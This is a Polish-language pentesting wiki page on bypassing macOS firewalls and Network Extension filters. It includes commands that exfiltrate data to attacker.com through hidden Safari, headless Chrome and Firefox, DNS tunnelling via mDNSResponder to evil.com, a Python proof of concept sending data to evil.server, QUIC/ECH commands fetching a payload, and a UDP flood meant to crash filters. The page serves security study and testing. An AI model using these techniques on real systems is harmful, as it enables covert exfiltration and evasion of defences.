# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Omijanie zapór sieciowych w macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Znalezione techniki

Poniższe techniki okazały się skuteczne w niektórych aplikacjach zapory sieciowej w macOS.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Nadużywanie nazw z białej listy

- Na przykład nazwanie złośliwego oprogramowania tak jak znane procesy macOS, np. **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Symulowane kliknięcie

- Jeśli zapora poprosi użytkownika o zgodę, spraw, by złośliwe oprogramowanie **kliknęło „Zezwól”**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Używaj plików binarnych podpisanych przez Apple**

- Na przykład **`curl`**, ale także inne, takie jak **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Znane domeny Apple

Zapora może zezwalać na połączenia ze znanymi domenami Apple, takimi jak **`apple.com`** lub **`icloud.com`**. iCloud może też posłużyć jako serwer C2.

### <span class="translation-source-anchor" id="generic-bypass"></span>Ogólne metody obejścia

Kilka pomysłów na obejście zapór sieciowych

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Sprawdź dozwolony ruch

Znajomość dozwolonego ruchu pomoże zidentyfikować potencjalne domeny z białej listy lub aplikacje, które mogą uzyskiwać do nich dostęp

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Nadużywanie DNS

W macOS proces **nie** komunikuje się bezpośrednio z serwerem DNS. Rozpoznawanie nazw odbywa się za pośrednictwem **XPC** przez **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), demona systemowego podpisanego przez Apple, więc każde zapytanie z komputera opuszcza hosta jako ruch **pochodzący od `mDNSResponder`** , a nie od procesu, który go zainicjował. Dlatego zapory zwykle bezwarunkowo ufają temu demonowi — zablokowanie go uniemożliwiłoby rozpoznawanie nazw w całym systemie.<sup>[[1]](#references)</sup>

Dzięki temu DNS pozostaje otwartym kanałem nawet wtedy, gdy zapora blokuje własne gniazda sieciowe złośliwego oprogramowania:<sup>[[1]](#references)</sup>

1. Złośliwe oprogramowanie próbuje połączyć się z `evil.com`. Jego **własne** połączenie wychodzące jest sprawdzane przez zaporę i **blokowane**.
2. Zamiast tego złośliwe oprogramowanie prosi `mDNSResponder` o **rozpoznanie** `evil.com` za pośrednictwem XPC.
3. Zapora sprawdza wynikowe zapytanie, rozpoznaje zaufany resolver podpisany przez Apple jako nadawcę i **zezwala na nie**.
4. Zapytanie dociera do serwera DNS — a jeśli atakujący zarządza serwerem autorytatywnym dla `evil.com`, kontroluje oba końce komunikacji.

Ponieważ atakujący kontroluje tę strefę, żadne „połączenie” nie jest potrzebne: dane są przemycane w **odpytanych etykietach** (np. `<encoded-chunk>.evil.com`), a polecenia wracają w **rekordach odpowiedzi** (TXT, A, CNAME…), co jest klasycznym tunelowaniem DNS wykorzystującym proces w pełni objęty białą listą.

Każdy proces bez uprawnień administratora może bezpośrednio sterować demonem, co jest łatwym sposobem na potwierdzenie, że ścieżka jest otwarta:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Za pośrednictwem aplikacji przeglądarkowych

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Za pośrednictwem wstrzykiwania do procesów

Jeśli możesz **wstrzyknąć kod do procesu** , który ma zezwolenie na łączenie się z dowolnym serwerem, możesz ominąć zabezpieczenia zapory:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Najnowsze luki umożliwiające obejście zapory macOS (2023–2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Obejście filtra treści internetowych (Czas przed ekranem) – **CVE-2024-44206**
W lipcu 2024 r. Apple załatało krytyczny błąd w Safari/WebKit, który zakłócał działanie systemowego „Filtra treści internetowych” używanego przez kontrolę rodzicielską Czasu przed ekranem.
Specjalnie spreparowany URI (na przykład z podwójnie zakodowanym w formacie URL ciągiem „://”) nie jest rozpoznawany przez listę ACL Czasu przed ekranem, ale jest akceptowany przez WebKit, więc żądanie jest wysyłane bez filtrowania. Każdy proces, który może otworzyć URL (w tym kod działający w piaskownicy lub niepodpisany), może więc uzyskać dostęp do domen jawnie zablokowanych przez użytkownika lub profil MDM.<sup>[[2]](#references)</sup>

Test praktyczny (niezałatany system):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Błąd kolejności reguł Packet Filter (PF) we wczesnej wersji macOS 14 „Sonoma”
W trakcie cyklu beta macOS 14 Apple wprowadziło regresję w opakowaniu przestrzeni użytkownika dla **`pfctl`**.
Reguły dodane ze słowem kluczowym `quick` (używanym przez wiele mechanizmów awaryjnego odcięcia VPN) były po cichu ignorowane, co powodowało wycieki ruchu, nawet gdy interfejs graficzny VPN/zapory informował o *blokowaniu*. Błąd potwierdziło kilku dostawców VPN; został naprawiony w wersji RC 2 (kompilacja 23A344).<sup>[[6]](#references)</sup>

Szybki test szczelności:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Nadużywanie usług pomocniczych podpisanych przez Apple (starsze wersje – przed macOS 11.2)
Przed macOS 11.2 lista **`ContentFilterExclusionList`** pozwalała około 50 plikom binarnym Apple, takim jak **`nsurlsessiond`** , oraz App Store omijać wszystkie zapory filtrujące gniazda zaimplementowane przy użyciu platformy Network Extension (LuLu, Little Snitch itp.).
Złośliwe oprogramowanie mogło po prostu uruchomić wykluczony proces — lub wstrzyknąć do niego kod — i tunelować własny ruch przez gniazdo, któremu już zezwolono. Apple całkowicie usunęło listę wykluczeń w macOS 11.2, ale ta technika nadal ma znaczenie w systemach, których nie można zaktualizować.<sup>[[3]](#references)</sup>

Przykładowy dowód koncepcji (przed wersją 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH do omijania filtrów domenowych Network Extension (macOS 12+)
Dostawcy NEFilter Packet/Data opierają się na SNI/ALPN z komunikatu TLS ClientHello. W przypadku **HTTP/3 przez QUIC (UDP/443)** i **szyfrowanego Client Hello (ECH)** SNI pozostaje zaszyfrowane, NetExt nie może przeanalizować ruchu, a reguły hostów często działają w trybie fail-open, umożliwiając złośliwemu oprogramowaniu dotarcie do zablokowanych domen bez korzystania z DNS.<sup>[[5]](#references)</sup>

Minimalny PoC:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Jeśli QUIC/ECH pozostaje włączone, jest to łatwy sposób na ominięcie filtrowania nazw hostów.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Niestabilność Network Extension w macOS 15 „Sequoia” (2024–2025)
Wczesne kompilacje 15.0/15.1 powodują awarie filtrów **Network Extension** firm trzecich (LuLu, Little Snitch, Defender, SentinelOne itp.). Gdy filtr uruchamia się ponownie, macOS usuwa reguły ruchu, a wiele produktów przechodzi w tryb fail-open. Zalewanie filtra tysiącami krótkich przepływów UDP (lub wymuszanie QUIC/ECH) może wielokrotnie wywoływać awarię i pozostawiać lukę umożliwiającą komunikację C2/eksfiltrację, podczas gdy interfejs graficzny nadal informuje, że zapora działa.<sup>[[4]](#references)</sup>

Szybka reprodukcja (bezpieczne środowisko testowe):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Wskazówki dotyczące narzędzi w nowoczesnym macOS

1. Sprawdź bieżące reguły PF generowane przez zapory z interfejsem graficznym:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Wylicz pliki binarne, które mają już uprawnienie *outgoing-network* (przydatne do podczepienia się):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Zarejestruj programowo własny filtr zawartości Network Extension w Objective-C/Swift.  
   Minimalny PoC niewymagający roota, który przekazuje pakiety do lokalnego gniazda, jest dostępny w kodzie źródłowym **LuLu** Patricka Wardle’a.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [DEF CON 26 — Patrick Wardle — Ogień i lód: tworzenie i łamanie zapór macOS](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Obejście filtra treści internetowych Apple zapewnia nieograniczony dostęp do zablokowanych treści (CVE-2024-44206) — Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple usuwa funkcję macOS pozwalającą aplikacjom omijać zabezpieczenia zapory — The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Produkty cyberbezpieczeństwa przestają działać po aktualizacji macOS Sequoia — SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Użyj ochrony sieci, aby zapobiegać połączeniom macOS z niebezpiecznymi witrynami — Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Naprawiono błąd zapory w macOS 14 Sonoma! — blog Mullvad VPN](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
